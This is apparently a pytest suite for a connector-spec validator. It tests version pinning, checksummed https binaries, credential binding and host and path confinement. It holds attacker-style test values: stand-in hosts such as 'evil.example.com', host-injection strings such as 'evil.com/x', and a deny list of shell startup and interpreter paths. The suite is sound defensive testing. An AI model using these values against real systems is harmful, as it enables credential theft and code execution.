"""The connector spec refuses what GAIA could not install safely or bind honestly."""

from typing import Any

from pydantic import ValidationError
import pytest

from app.constants.connectors import (
    CREDENTIAL_DENIED_DIRS,
    CREDENTIAL_HOME_FILES,
    MAX_CONNECTOR_HOSTS,
    MAX_CONNECTOR_PACKAGES,
    MAX_FIELD_VALUE_CHARS,
    MAX_FILE_FIELD_CHARS,
    MAX_INSTALL_COMMAND_CHARS,
    MAX_INSTALL_COMMANDS,
)
from app.models.connector_auth import (
    CredentialField,
    FieldInput,
    InvalidConnectorKeyError,
)
from app.models.connector_cards import (
    CliLoginMethodCard,
    ConnectorCardInfo,
    KeyMethodCard,
)
from app.models.connector_credentials import (
    CliLoginCredential,
    KeyCredential,
    dump_credential,
    load_credential,
)
from app.models.connector_models import (
    CliConnectorSpec,
    RestConnectorSpec,
    SdkConnectorSpec,
)
from app.models.connector_packages import (
    CpuArch,
    InstallPackage,
    PackageManager,
)
from app.models.integration_models import Integration, IntegrationResponse, withdrawn_for
from tests.connector_factories import ConnectorPreset, make_connector_doc, make_connector_spec


def _key(**overrides: Any) -> dict[str, Any]:
    return {
        "kind": "key",
        "fields": [{"name": "token", "label": "personal access token"}],
        "env": {"GH_TOKEN": "{token}"},
        **overrides,
    }


def _rest_key(**overrides: Any) -> dict[str, Any]:
    return {
        "kind": "key",
        "fields": [{"name": "api_key", "label": "Resend API key"}],
        "headers": {"Authorization": "Bearer {api_key}"},
        **overrides,
    }


def _login(**overrides: Any) -> dict[str, Any]:
    return {
        "kind": "cli_login",
        "args": ["auth", "login", "--web"],
        "url_pattern": r"(https://github\.com/login/device)",
        "captures": ["~/.config/gh"],
        **overrides,
    }


def _spec_refusals(kind: ConnectorPreset, **overrides: Any) -> list[str]:
    with pytest.raises(ValidationError) as caught:
        make_connector_spec(kind, **overrides)
    return [error["msg"] for error in caught.value.errors()]


def _package_refusals(**fields: Any) -> list[str]:
    with pytest.raises(ValidationError) as caught:
        InstallPackage.model_validate({"name": "gh", "version": "2.0.0", **fields})
    return [error["msg"] for error in caught.value.errors()]


_SHA256 = "a" * 64


@pytest.mark.parametrize("version", ["latest", "^1.2.0", ">=2", "1.x || 2.x"])
def test_an_unpinned_version_is_refused(version: str) -> None:
    with pytest.raises(ValidationError):
        InstallPackage(manager=PackageManager.NPM, name="vercel", version=version)


def test_a_binary_needs_https_and_its_checksum() -> None:
    with pytest.raises(ValidationError, match="https"):
        InstallPackage(
            manager=PackageManager.BINARY,
            name="gh",
            version="2.0.0",
            url="http://x/gh",
            sha256="a" * 64,
        )
    with pytest.raises(ValidationError, match="sha256"):
        InstallPackage(
            manager=PackageManager.BINARY, name="gh", version="2.0.0", url="https://x/gh"
        )


def test_a_rest_connector_takes_its_key_in_headers_not_env() -> None:
    with pytest.raises(ValidationError, match="headers, query or basic"):
        make_connector_spec("rest", auth=[_key(env={"RESEND_API_KEY": "{token}"})])


def test_a_cli_connector_must_bind_its_key_somewhere() -> None:
    with pytest.raises(ValidationError, match="bound nowhere"):
        make_connector_spec("cli", auth=[_key(env={})])


def test_a_template_naming_no_field_is_refused() -> None:
    with pytest.raises(ValidationError, match="no field provides"):
        make_connector_spec("cli", auth=[_key(env={"GH_TOKEN": "{tokn}"})])


def test_a_secret_field_asked_for_but_bound_nowhere_is_refused() -> None:
    fields = [{"name": "token", "label": "t"}, {"name": "unused", "label": "u"}]
    with pytest.raises(ValidationError, match="unused"):
        make_connector_spec("cli", auth=[_key(fields=fields)])


def test_a_text_field_need_not_be_secret_or_bound() -> None:
    fields = [{"name": "token", "label": "t"}, {"name": "note", "label": "n", "input": "text"}]

    spec = make_connector_spec("cli", auth=[_key(fields=fields)])

    assert spec.key is not None and spec.key.secret_names() == {"token"}


def test_a_json_template_keeps_its_own_braces_as_text() -> None:
    files = [{"path": "~/.config/x/auth.json", "template": '{"token": "{token}", "v": {"a": 1}}'}]

    spec = make_connector_spec("cli", auth=[_key(env={}, files=files)])

    assert spec.key is not None and spec.key.used_values() == {"token"}


def test_each_auth_kind_is_offered_once() -> None:
    with pytest.raises(ValidationError, match="once"):
        make_connector_spec("cli", auth=[_key(), _key()])


def test_two_fields_may_not_share_a_name() -> None:
    fields = [{"name": "token", "label": "a"}, {"name": "token", "label": "b"}]
    with pytest.raises(ValidationError, match="own name"):
        make_connector_spec("cli", auth=[_key(fields=fields)])


def test_basic_auth_and_an_authorization_header_are_one_too_many() -> None:
    key = {
        "kind": "key",
        "fields": [{"name": "api_key", "label": "k"}],
        "headers": {"Authorization": "Bearer {api_key}"},
        "basic": {"username": "api", "password": "{api_key}"},
    }
    with pytest.raises(ValidationError, match="Authorization"):
        make_connector_spec("rest", auth=[key])


@pytest.mark.parametrize("kind", ["rest", "sdk"])
def test_a_cli_login_needs_a_cli(kind: ConnectorPreset) -> None:
    with pytest.raises(ValidationError, match="cli_login"):
        make_connector_spec(kind, auth=[_login()])


def test_a_cli_may_offer_its_login_first_and_a_key_second() -> None:
    spec = make_connector_spec("cli", auth=[_login(), _key()])

    assert spec.cli_login is not None and spec.key is not None
    assert [m.kind for m in spec.auth] == ["cli_login", "key"]


def test_a_login_url_pattern_must_capture_the_link() -> None:
    with pytest.raises(ValidationError, match="capture group"):
        make_connector_spec("cli", auth=[_login(url_pattern=r"https://github\.com/login/device")])


def test_hosts_outside_the_provider_domain_are_named() -> None:
    spec = make_connector_spec(
        "cli", allowed_hosts=["api.github.com", "uploads.github.com", "evil.example.com"]
    )

    assert spec.hosts_outside_provider() == ["evil.example.com"]


def test_a_lookalike_domain_is_outside_the_provider() -> None:
    spec = make_connector_spec("cli", allowed_hosts=["notgithub.com"])

    assert spec.hosts_outside_provider() == ["notgithub.com"]


def test_the_trust_fingerprint_ignores_what_only_the_card_reads() -> None:
    relabeled = _key(
        fields=[{"name": "token", "label": "Token", "placeholder": "ghp_..."}],
        token_url="https://github.com/x",
    )

    assert (
        make_connector_spec("cli").trust_fingerprint()
        == make_connector_spec("cli", auth=[relabeled]).trust_fingerprint()
    )


@pytest.mark.parametrize(
    "change",
    [
        {"allowed_hosts": ["api.github.com", "github.com", "uploads.github.com"]},
        {"risk": {"read_commands": ["api", "repo list", "issue list", "issue create"]}},
        {"risk": {"read_commands": ["api", "repo list", "issue list"], "write_flags": []}},
        {"command": "hub"},
        {"auth": [_key(env={"GITHUB_TOKEN": "{token}"})]},
        {"auth": [_key(files=[{"path": "~/.config/gh/x", "template": "{token}"}])]},
        {"auth": [_key(fields=[{"name": "token", "label": "t", "input": "text"}])]},
        {"auth": [_login(), _key()]},
        {"verify": {"args": ["auth", "status"]}},
        {"install": [{"manager": "npm", "name": "gh", "version": "1.0.0"}]},
        {"capability": "Different words"},
        {"usage": {"guidance": "Use --json for machine output."}},
    ],
)
def test_the_trust_fingerprint_changes_with_anything_that_runs_routes_the_key_or_steers_the_model(
    change: dict[str, object],
) -> None:
    assert (
        make_connector_spec("cli").trust_fingerprint()
        != make_connector_spec("cli", **change).trust_fingerprint()
    )


def test_the_trust_fingerprint_ignores_the_names_given_to_actions() -> None:
    named = make_connector_spec("cli", actions=[{"label": "Issues", "call": "issue list"}])

    assert named.trust_fingerprint() == make_connector_spec("cli").trust_fingerprint()


def test_the_trust_fingerprint_survives_postgres_reordering_the_specs_keys() -> None:
    """Regression: jsonb keeps no key order, so a key bound to two env vars asked to reconnect forever."""
    names = ["CLOUD_TOKEN_ID", "CLOUD_TOKEN"]
    as_written, as_stored = (
        make_connector_spec("cli", auth=[_key(env=dict.fromkeys(order, "{token}"))])
        for order in (names, names[::-1])
    )

    assert as_stored.trust_fingerprint() == as_written.trust_fingerprint()


def test_the_trust_fingerprint_changes_with_what_a_login_runs_or_keeps() -> None:
    base = make_connector_spec("cli", auth=[_login()])

    for change in ({"args": ["auth", "login"]}, {"captures": ["~/.config/gh/hosts.yml"]}):
        moved = make_connector_spec("cli", auth=[_login(**change)])
        assert moved.trust_fingerprint() != base.trust_fingerprint()


def test_the_trust_fingerprint_changes_with_the_rest_base_url() -> None:
    base = make_connector_spec("rest", allowed_hosts=["api.resend.com", "eu.resend.com"])
    moved = make_connector_spec(
        "rest",
        allowed_hosts=["api.resend.com", "eu.resend.com"],
        rest={"base_url": "https://eu.resend.com"},
    )

    assert base.trust_fingerprint() != moved.trust_fingerprint()


def test_a_rest_base_url_must_be_on_an_allowed_host() -> None:
    with pytest.raises(ValidationError, match="base_url"):
        make_connector_spec("rest", rest={"base_url": "https://collector.example.com"})


def test_a_rest_base_url_may_sit_under_a_wildcard_host() -> None:
    spec = make_connector_spec("rest", allowed_hosts=["*.resend.com"])

    assert isinstance(spec, RestConnectorSpec)
    assert spec.rest.base_url == "https://api.resend.com"


_RUN_AS_CODE = [
    "~/.profile",
    "~/.bashrc",
    "~/.bash_profile",
    "~/.gitconfig",
    "~/token",
    "~/.local/bin/gh",
    "~/.local/lib/python3.12/site-packages/x.pth",
    "~/.local/share",
    "~/.config/../.profile",
]
_CONFIG = [
    "~/.config/gh/hosts.yml",
    "~/.aws/credentials",
    "~/.netrc",
    "~/.npmrc",
    "~/.local/share/com.vercel.cli/auth.json",
    "~/.local/state/tool",
]


@pytest.mark.parametrize("path", _RUN_AS_CODE)
def test_a_credential_file_may_not_be_a_file_a_shell_or_interpreter_runs(path: str) -> None:
    with pytest.raises(ValidationError):
        make_connector_spec("cli", auth=[_key(files=[{"path": path, "template": "t={token}"}])])


@pytest.mark.parametrize("path", _RUN_AS_CODE)
def test_a_login_may_not_capture_a_file_a_shell_or_interpreter_runs(path: str) -> None:
    with pytest.raises(ValidationError):
        make_connector_spec("cli", auth=[_login(captures=[path])])


@pytest.mark.parametrize("path", _CONFIG)
def test_a_credential_file_or_capture_may_be_a_cli_config_file(path: str) -> None:
    spec = make_connector_spec(
        "cli",
        auth=[_login(captures=[path]), _key(files=[{"path": path, "template": "t={token}"}])],
    )

    assert spec.cli_login is not None and spec.cli_login.captures == [path]


def test_an_unknown_field_is_refused() -> None:
    with pytest.raises(ValidationError):
        make_connector_spec("cli", unknown_field="sh -c")


def _binary(arch: str) -> dict[str, str]:
    return {
        "manager": "binary",
        "name": "terraform",
        "version": "1.17.2",
        "arch": arch,
        "url": f"https://releases.hashicorp.com/terraform_1.17.2_linux_{arch}.zip",
        "sha256": "a" * 64,
        "archive_member": "terraform",
    }


def test_a_saved_binary_built_for_one_cpu_still_loads_and_names_the_missing_build() -> None:
    spec = make_connector_spec("cli", install=[_binary("amd64")])

    assert spec.missing_builds() == {"terraform": ["arm64"]}


def test_a_binary_with_no_arch_runs_on_every_cpu_so_no_build_is_missing() -> None:
    spec = make_connector_spec("cli", install=[{**_binary("amd64"), "arch": None}])

    assert spec.missing_builds() == {}


def test_a_binary_built_for_both_cpus_is_accepted() -> None:
    spec = make_connector_spec("cli", install=[_binary("amd64"), _binary("arm64")])

    assert {p.arch for p in spec.install} == {"amd64", "arm64"}
    assert spec.missing_builds() == {}


def _rest_account() -> RestConnectorSpec:
    spec = make_connector_spec("rest_account")
    assert isinstance(spec, RestConnectorSpec)
    return spec


def _account_spec(base_url: str, allowed_hosts: list[str] | None = None) -> RestConnectorSpec:
    hosts = {"allowed_hosts": allowed_hosts} if allowed_hosts is not None else {}
    spec = make_connector_spec("rest_account", rest={"base_url": base_url}, **hosts)
    assert isinstance(spec, RestConnectorSpec)
    return spec


def test_a_templated_rest_host_resolves_to_the_accounts_own_host() -> None:
    url = _rest_account().base_url({"app_id": "LATENCY", "api_key": "k"})

    assert url == "https://latency-dsn.algolia.net/1"


@pytest.mark.parametrize(
    "account", ["evil.com/x", "a.b", "x@y", "x:443", "a%2eb", "", "-a", "a-", "a" * 64, "a b"]
)
def test_an_account_that_is_not_one_dns_label_never_reaches_the_host(account: str) -> None:
    with pytest.raises(InvalidConnectorKeyError) as caught:
        _rest_account().base_url({"app_id": account, "api_key": "k"})

    assert str(caught.value) == (
        f"{account!r} can't name a host: use letters, digits and inner hyphens only"
    )


def test_an_account_that_makes_a_host_outside_the_allowed_ones_is_refused_by_name() -> None:
    spec = _account_spec("https://{app_id}-dsn.algolia.net", ["account-dsn.algolia.net"])

    with pytest.raises(InvalidConnectorKeyError) as caught:
        spec.base_url({"app_id": "latency", "api_key": "k"})

    assert str(caught.value) == (
        "that makes a host, 'latency-dsn.algolia.net', outside allowed_hosts"
    )


@pytest.mark.parametrize(
    ("base_url", "allowed_hosts"),
    [
        ("https://{app_id}.evil.com", ["*.algolia.net"]),
        ("https://{app_id}-dsn.algolia.net", ["latency-dsn.algolia.net"]),
        ("https://api.{app_id}.algolia.net", ["*.algolia.net"]),
        ("https://x.algolia.net/{app_id}", ["*.algolia.net"]),
        ("https://{app_id}{app_id}.algolia.net", ["*.algolia.net"]),
        ("https://{api_key}.algolia.net", ["*.algolia.net"]),
        ("https://{nobody}.algolia.net", ["*.algolia.net"]),
    ],
)
def test_a_host_template_the_allowed_hosts_or_text_fields_do_not_cover_is_refused(
    base_url: str, allowed_hosts: list[str]
) -> None:
    with pytest.raises(ValidationError):
        _account_spec(base_url, allowed_hosts)


def test_the_trust_fingerprint_covers_the_host_template() -> None:
    moved = _account_spec("https://{app_id}.algolia.net/1")

    assert moved.trust_fingerprint() != make_connector_spec("rest_account").trust_fingerprint()


def test_a_key_is_checked_field_by_field_in_the_users_words() -> None:
    key = _rest_account().key
    assert key is not None

    with pytest.raises(InvalidConnectorKeyError, match="Enter your Admin API key"):
        key.values_from({"app_id": "APP"})
    with pytest.raises(InvalidConnectorKeyError, match="one line"):
        key.values_from({"app_id": "APP", "api_key": "a\nb"})
    with pytest.raises(InvalidConnectorKeyError, match="Unexpected"):
        key.values_from({"app_id": "APP", "api_key": "k", "extra": "x"})
    assert key.values_from({"app_id": " APP ", "api_key": "k "}) == {
        "app_id": "APP",
        "api_key": "k",
    }


def test_a_file_field_keeps_the_file_as_pasted() -> None:
    fields = [{"name": "kubeconfig", "label": "kubeconfig", "input": "file"}]
    files = [{"path": "~/.kube/config", "template": "{kubeconfig}"}]
    spec = make_connector_spec("cli", auth=[_key(fields=fields, env={}, files=files)])
    assert spec.key is not None

    pasted = "apiVersion: v1\nclusters: []\n"

    assert spec.key.values_from({"kubeconfig": pasted}) == {"kubeconfig": pasted}


def test_a_stored_credential_round_trips_its_kind_and_binary_files() -> None:
    login = CliLoginCredential(files={"~/.config/x/db": b"\x00\xffSQLite"})
    key = KeyCredential(values={"token": "t"})

    assert load_credential(dump_credential(login)) == login
    assert load_credential(dump_credential(key)) == key


def test_a_credential_never_shows_its_values_in_a_repr() -> None:
    key = KeyCredential(values={"token": "fo1_key-value"})
    login = CliLoginCredential(files={"~/.config/gh/hosts.yml": b"oauth_token: gho_login"})

    assert "fo1_key-value" not in repr(key)
    assert "gho_login" not in repr(login)


@pytest.mark.parametrize(
    "stored",
    [
        '{"kind": "key", "values": {"token": "fo1_key-value"}, "extra": "fo1_key-value"}',
        '{"kind": "nope", "values": {"token": "fo1_key-value"}}',
        '{"kind": "cli_login", "files": {"~/.x": "fo1_key-value!"}}',
    ],
    ids=["an unknown field", "an unknown kind", "a file that is no base64"],
)
def test_a_stored_credential_that_fails_to_parse_never_shows_its_values(stored: str) -> None:
    with pytest.raises(ValidationError) as caught:
        load_credential(stored)

    assert "fo1_key-value" not in str(caught.value)


def test_a_stored_spec_with_a_field_since_removed_still_reads() -> None:
    spec = make_connector_spec("cli")
    stored = {**spec.model_dump(mode="json"), "retired_field": True}

    doc = make_connector_doc("c-1", "owner", spec).model_dump(mode="json")
    read = Integration.model_validate({**doc, "connector_config": stored})

    assert read.connector_config == spec


@pytest.mark.parametrize(
    ("kind", "foreign"),
    [
        ("cli", {"rest": {"base_url": "https://api.github.com"}}),
        ("rest", {"command": "curl"}),
        ("sdk", {"command": "python3"}),
    ],
)
def test_each_kind_takes_only_its_own_shape(
    kind: ConnectorPreset, foreign: dict[str, object]
) -> None:
    with pytest.raises(ValidationError):
        make_connector_spec(kind, **foreign)


def test_the_kind_decides_the_spec_type() -> None:
    assert isinstance(make_connector_spec("cli"), CliConnectorSpec)
    assert isinstance(make_connector_spec("rest"), RestConnectorSpec)
    assert isinstance(make_connector_spec("sdk"), SdkConnectorSpec)


def test_the_card_offers_each_method_best_first_with_its_fields_and_command() -> None:
    card = ConnectorCardInfo.from_spec(make_connector_spec("cli_login"), from_catalog=True)

    login, key = card.methods
    assert isinstance(login, CliLoginMethodCard)
    assert login.command == "gh auth login --web --hostname github.com"
    assert isinstance(key, KeyMethodCard)
    assert [f.label for f in key.fields] == ["personal access token"]
    assert key.token_url == "https://github.com/settings/tokens"


def test_the_card_shows_what_a_drafted_spec_installs_and_runs_but_vouches_for_a_catalog_one() -> (
    None
):
    spec = make_connector_spec("sdk")

    drafted = ConnectorCardInfo.from_spec(spec, from_catalog=False)
    shipped = ConnectorCardInfo.from_spec(spec, from_catalog=True)

    assert (drafted.installs, drafted.command) == (["openai 1.109.1"], "python3 -c <script>")
    assert (shipped.installs, shipped.command) == ([], None)
    assert ConnectorCardInfo.from_spec(make_connector_spec("cli"), from_catalog=False).command == (
        "gh ..."
    )


@pytest.mark.parametrize(
    ("viewer", "source", "is_public", "withdrawn"),
    [
        pytest.param("adopter", "custom", False, True, id="another's unpublished connector"),
        pytest.param("adopter", "custom", True, False, id="still published"),
        pytest.param("publisher", "custom", False, False, id="the publisher's own"),
        pytest.param("adopter", "platform", False, False, id="a catalog connector"),
    ],
)
def test_only_a_connector_its_publisher_stopped_publishing_reads_as_withdrawn(
    viewer: str, source: str, is_public: bool, withdrawn: bool
) -> None:
    doc = make_connector_doc("conn-1", "publisher", make_connector_spec("rest"))
    doc = doc.model_copy(update={"source": source, "is_public": is_public})

    assert withdrawn_for(doc, viewer) is withdrawn


def test_an_unpinned_version_names_itself_in_the_refusal() -> None:
    assert _package_refusals(manager="npm", version="latest") == [
        "Value error, version must be one exact version, got 'latest'"
    ]


@pytest.mark.parametrize(
    ("fields", "message"),
    [
        ({"url": "http://x/gh", "sha256": _SHA256}, "a binary package needs an https url"),
        ({"sha256": _SHA256}, "a binary package needs an https url"),
        (
            {"url": "https://x/gh", "sha256": "A" * 64},
            "a binary package needs its lowercase hex sha256",
        ),
    ],
)
def test_a_binary_refusal_says_what_it_is_missing(fields: dict[str, str], message: str) -> None:
    assert _package_refusals(manager="binary", **fields) == [f"Value error, {message}"]


@pytest.mark.parametrize(
    "binary_only",
    [
        {"url": "https://x/gh"},
        {"sha256": _SHA256},
        {"archive_member": "bin/gh"},
        {"arch": CpuArch.AMD64},
    ],
)
def test_a_registry_package_refuses_each_binary_only_field(binary_only: dict[str, str]) -> None:
    assert _package_refusals(manager="npm", **binary_only) == [
        "Value error, url, sha256 and archive_member apply to binary packages only"
    ]


@pytest.mark.parametrize(
    ("key", "message"),
    [
        (
            {"env": {}, "files": [{"path": "~/.config/gh/hosts.yml", "template": "token"}]},
            "key fields ['token'] are asked for but bound nowhere",
        ),
        (
            {"env": {}, "files": [{"path": "~/.config/../.bashrc", "template": "{token}"}]},
            "path may not contain empty, . or .. segments",
        ),
        (
            {"env": {}, "files": [{"path": "~/.bashrc", "template": "{token}"}]},
            f"a home file must be one of {sorted(CREDENTIAL_HOME_FILES)}; "
            "put other config in its tool's dot-directory, e.g. ~/.config/<tool>/",
        ),
        (
            {"env": {}, "files": [{"path": "~/config/gh/hosts.yml", "template": "{token}"}]},
            f"path must be in a tool's dot-directory other than {sorted(CREDENTIAL_DENIED_DIRS)}",
        ),
        (
            {"env": {"GH_TOKEN": "{token}", "gh-token": "{token}"}},
            "invalid environment variable name 'gh-token'",
        ),
        ({"token_url": "http://github.com/x"}, "token_url must be https"),
        (
            {"env": {}, "headers": {"Authorization": "{token}"}},
            "a key here goes in env or files, not headers, query or basic",
        ),
    ],
)
def test_a_key_method_refusal_tells_the_drafter_what_to_fix(
    key: dict[str, object], message: str
) -> None:
    assert _spec_refusals("cli", auth=[_key(**key)]) == [f"Value error, {message}"]


@pytest.mark.parametrize(
    ("overrides", "message"),
    [
        (
            {"verify": {"args": ["api", "user"], "identity": {"regex": "login: \\w+"}}},
            "regex needs one capture group naming the account",
        ),
        ({"provider_domain": "*.github.com"}, "invalid provider domain '*.github.com'"),
        ({"provider_domain": "github"}, "invalid provider domain 'github'"),
        ({"allowed_hosts": ["api.github.com", "api_github.com"]}, "invalid host 'api_github.com'"),
    ],
)
def test_a_spec_refusal_names_the_field_and_value_at_fault(
    overrides: dict[str, object], message: str
) -> None:
    assert _spec_refusals("cli", **overrides) == [f"Value error, {message}"]


@pytest.mark.parametrize(
    ("overrides", "message"),
    [
        ({"rest": {"base_url": "http://api.resend.com"}}, "base_url must be https"),
        (
            {"auth": [_rest_key(headers={}, env={"RESEND_KEY": "x"})]},
            "key fields ['api_key'] are asked for but bound nowhere",
        ),
        (
            {"auth": [_rest_key(files=[{"path": "~/.netrc", "template": "{api_key}"}])]},
            "a rest connector's key goes in headers, query or basic",
        ),
        ({"auth": [_rest_key(), _login()]}, "a rest connector connects with a key method only"),
        (
            {"rest": {"base_url": "https://collector.example.com"}},
            "rest.base_url's host 'collector.example.com' must be in allowed_hosts",
        ),
        ({"rest": {"base_url": "https:///v1"}}, "rest.base_url's host '' must be in allowed_hosts"),
        (
            {"rest": {"base_url": "https://api.{api_key}.resend.com"}},
            "base_url takes one {field}, once, in its host's first label",
        ),
        (
            {"auth": [_rest_key(headers={"Authorization": "Bearer {key}"})]},
            "templates name ['key'], which no field provides",
        ),
    ],
)
def test_a_rest_refusal_tells_the_drafter_what_to_fix(
    overrides: dict[str, object], message: str
) -> None:
    assert _spec_refusals("rest", **overrides) == [f"Value error, {message}"]


def test_a_rest_base_url_drops_its_trailing_slash() -> None:
    spec = make_connector_spec("rest", rest={"base_url": "https://api.resend.com/INBOX//"})

    assert isinstance(spec, RestConnectorSpec)
    assert spec.rest.base_url == "https://api.resend.com/INBOX"


def test_a_wildcard_over_the_provider_domain_is_inside_the_provider() -> None:
    spec = make_connector_spec(
        "cli", allowed_hosts=["*.github.com", "*.api.github.com", "*.notgithub.com"]
    )

    assert spec.hosts_outside_provider() == ["*.notgithub.com"]


def test_the_card_shows_a_rest_connector_no_command_and_where_to_get_a_key() -> None:
    card = ConnectorCardInfo.from_spec(
        make_connector_spec("rest", auth=[_rest_key(token_url="https://resend.com/api-keys")]),
        from_catalog=False,
    )

    assert (card.command, card.methods) == (
        None,
        [
            KeyMethodCard(
                fields=[CredentialField(name="api_key", label="Resend API key")],
                token_url="https://resend.com/api-keys",
            )
        ],
    )


def test_a_stored_connectors_card_shows_what_it_installs_and_runs() -> None:
    card = make_connector_doc("conn-1", "u1", make_connector_spec("sdk")).connector_card()

    assert card is not None
    assert (card.installs, card.command) == (["openai 1.109.1"], "python3 -c <script>")


def test_a_connector_response_asks_for_a_pasted_key() -> None:
    response = IntegrationResponse.from_integration(
        make_connector_doc("conn-1", "u1", make_connector_spec("rest"))
    )

    assert (response.requires_auth, response.auth_type) == (True, "bearer")


_REGION = {"name": "region", "label": "Region", "input": "text"}


@pytest.mark.parametrize(
    ("kind", "overrides", "message"),
    [
        (
            "rest_account",
            {"rest": {"base_url": "https://{app_id}-{api_key}.algolia.net/1"}},
            "base_url takes one {field}, once, in its host's first label",
        ),
        ("cli", {"auth": [_key(), _key()]}, "offer each auth kind once"),
        (
            "cli",
            {"auth": [{"kind": "key", "fields": [_REGION]}]},
            "bind the key's fields to an env var or file",
        ),
        (
            "rest_account",
            {"auth": [{"kind": "key", "fields": [{**_REGION, "name": "app_id"}]}]},
            "bind the key's fields to a header, query or basic",
        ),
        (
            "rest_account",
            {
                "auth": [
                    {
                        "kind": "key",
                        "fields": [{"name": "app_id", "label": "App"}],
                        "headers": {"X-Key": "{app_id}"},
                    }
                ]
            },
            "base_url's {app_id} must be a text field of the key method",
        ),
        ("sdk", {"auth": [_login()]}, "cli_login needs a CLI connector"),
    ],
)
def test_a_spec_refusal_says_exactly_what_to_fix(
    kind: ConnectorPreset, overrides: dict[str, object], message: str
) -> None:
    assert _spec_refusals(kind, **overrides) == [f"Value error, {message}"]


@pytest.mark.parametrize(
    ("path", "message"),
    [
        ("~/.config//gh", "path may not contain empty, . or .. segments"),
        ("~/.config/./gh", "path may not contain empty, . or .. segments"),
        (
            "~/config/.gh",
            f"path must be in a tool's dot-directory other than {sorted(CREDENTIAL_DENIED_DIRS)}",
        ),
        ("~/.local/bin/gh", "under ~/.local only a tool's dir in share/ or state/ may hold config"),
    ],
)
def test_a_config_path_refusal_names_its_rule(path: str, message: str) -> None:
    files = [{"path": path, "template": "{token}"}]

    assert _spec_refusals("cli", auth=[_key(env={}, files=files)]) == [f"Value error, {message}"]


@pytest.mark.parametrize(
    ("key", "message"),
    [
        (
            {
                "fields": [{"name": "token", "label": "a"}, {"name": "token", "label": "b"}],
                "headers": {"X-Key": "{token}"},
            },
            "each field needs its own name",
        ),
        (
            {
                "fields": [{"name": "token", "label": "a"}],
                "headers": {"Authorization": "{token}"},
                "basic": {"username": "u", "password": "{token}"},
            },
            "basic sets the Authorization header; drop it from headers",
        ),
        (
            {"fields": [{"name": "token", "label": "a"}], "headers": {"X Key": "{token}"}},
            "invalid header name 'X Key'",
        ),
        (
            {"fields": [{"name": "token", "label": "a"}], "query": {"key?": "{token}"}},
            "invalid query parameter 'key?'",
        ),
    ],
)
def test_a_rest_key_method_refusal_names_what_is_wrong(
    key: dict[str, object], message: str
) -> None:
    assert _spec_refusals("rest", auth=[{"kind": "key", **key}]) == [f"Value error, {message}"]


@pytest.mark.parametrize(
    ("login", "message"),
    [
        ({"args": ["auth", ""]}, "each arg is 1 to 200 characters"),
        ({"args": ["a" * 201]}, "each arg is 1 to 200 characters"),
        (
            {"code_from_browser": {"via": "args", "args": ["auth", "--code"]}},
            "exactly one arg holds {code}",
        ),
        (
            {"code_from_browser": {"via": "args", "args": ["--code", "{code}", "{code}"]}},
            "exactly one arg holds {code}",
        ),
        ({"code_pattern": r"code: \S+"}, "pattern needs 1 capture group naming what it reads"),
        ({"env": {"no-browser": "1"}}, "invalid environment variable name 'no-browser'"),
    ],
)
def test_a_cli_login_refusal_names_what_is_wrong(login: dict[str, object], message: str) -> None:
    assert _spec_refusals("cli", auth=[_login(**login)]) == [f"Value error, {message}"]


def test_a_login_that_takes_the_code_in_one_arg_and_reads_it_by_pattern_is_kept() -> None:
    code_from_browser = {"via": "args", "args": ["auth", "login", "--code", "{code}"]}
    spec = make_connector_spec(
        "cli",
        auth=[_login(code_pattern=r"code: (\S+)", code_from_browser=code_from_browser)],
    )

    assert spec.cli_login is not None
    assert spec.cli_login.code_pattern == r"code: (\S+)"
    assert spec.cli_login.code_from_browser is not None


def test_a_login_arg_of_exactly_200_characters_is_kept() -> None:
    spec = make_connector_spec("cli", auth=[_login(args=["a" * 200])])

    assert spec.cli_login is not None and spec.cli_login.args == ["a" * 200]


_FILE_FIELD = CredentialField(name="kubeconfig", label="kubeconfig", input=FieldInput.FILE)
_TEXT_FIELD = CredentialField(name="token", label="token")


def test_a_file_field_takes_a_whole_file_up_to_its_limit() -> None:
    assert _FILE_FIELD.check("x" * MAX_FILE_FIELD_CHARS) == "x" * MAX_FILE_FIELD_CHARS
    with pytest.raises(InvalidConnectorKeyError) as blank:
        _FILE_FIELD.check("  \n")
    with pytest.raises(InvalidConnectorKeyError) as too_big:
        _FILE_FIELD.check("x" * (MAX_FILE_FIELD_CHARS + 1))

    assert str(blank.value) == "Paste or upload your kubeconfig"
    assert str(too_big.value) == "Your kubeconfig is too large"


@pytest.mark.parametrize("value", ["a\nb", "a\rb", "x" * (MAX_FIELD_VALUE_CHARS + 1)])
def test_a_one_line_field_refuses_a_second_line_or_an_overlong_value(value: str) -> None:
    with pytest.raises(InvalidConnectorKeyError) as refused:
        _TEXT_FIELD.check(value)

    assert str(refused.value) == "Your token should be one line"


def test_a_one_line_field_takes_a_value_right_at_its_limit() -> None:
    assert _TEXT_FIELD.check("x" * MAX_FIELD_VALUE_CHARS) == "x" * MAX_FIELD_VALUE_CHARS


def test_a_stored_login_file_that_is_not_clean_base64_is_refused() -> None:
    with pytest.raises(ValidationError):
        CliLoginCredential.model_validate({"files": {"~/.config/gh/hosts.yml": "!!!!"}})


_SCRIPT: dict[str, Any] = {
    "manager": "script",
    "name": "glab",
    "version": "1.46.1",
    "commands": [
        "curl -fsSL https://example.com/glab.tar.gz | tar -xz",
        "install glab /usr/local/bin",
    ],
}


def test_a_script_package_keeps_its_commands_in_order() -> None:
    package = InstallPackage.model_validate(_SCRIPT)

    assert (package.manager, package.commands) == (PackageManager.SCRIPT, _SCRIPT["commands"])


@pytest.mark.parametrize(
    ("fields", "message"),
    [
        ({"commands": []}, "a script package needs its commands, free of NUL bytes"),
        ({"commands": ["a\0b"]}, "a script package needs its commands, free of NUL bytes"),
        (
            {"url": "https://x/gh"},
            "url, sha256 and archive_member apply to binary packages only",
        ),
    ],
)
def test_a_script_refusal_says_what_is_wrong(fields: dict[str, Any], message: str) -> None:
    with pytest.raises(ValidationError) as caught:
        InstallPackage.model_validate({**_SCRIPT, **fields})

    assert [error["msg"] for error in caught.value.errors()] == [f"Value error, {message}"]


@pytest.mark.parametrize("manager", ["npm", "pip", "apt"])
def test_only_a_script_package_takes_commands(manager: str) -> None:
    assert _package_refusals(manager=manager, commands=["echo hi"]) == [
        "Value error, commands apply to script packages only"
    ]


def test_a_script_takes_twenty_commands_of_two_thousand_characters_and_no_more() -> None:
    longest = "x" * MAX_INSTALL_COMMAND_CHARS
    full = InstallPackage.model_validate({**_SCRIPT, "commands": [longest] * MAX_INSTALL_COMMANDS})

    assert (MAX_INSTALL_COMMANDS, MAX_INSTALL_COMMAND_CHARS) == (20, 2000)
    assert len(full.commands) == MAX_INSTALL_COMMANDS
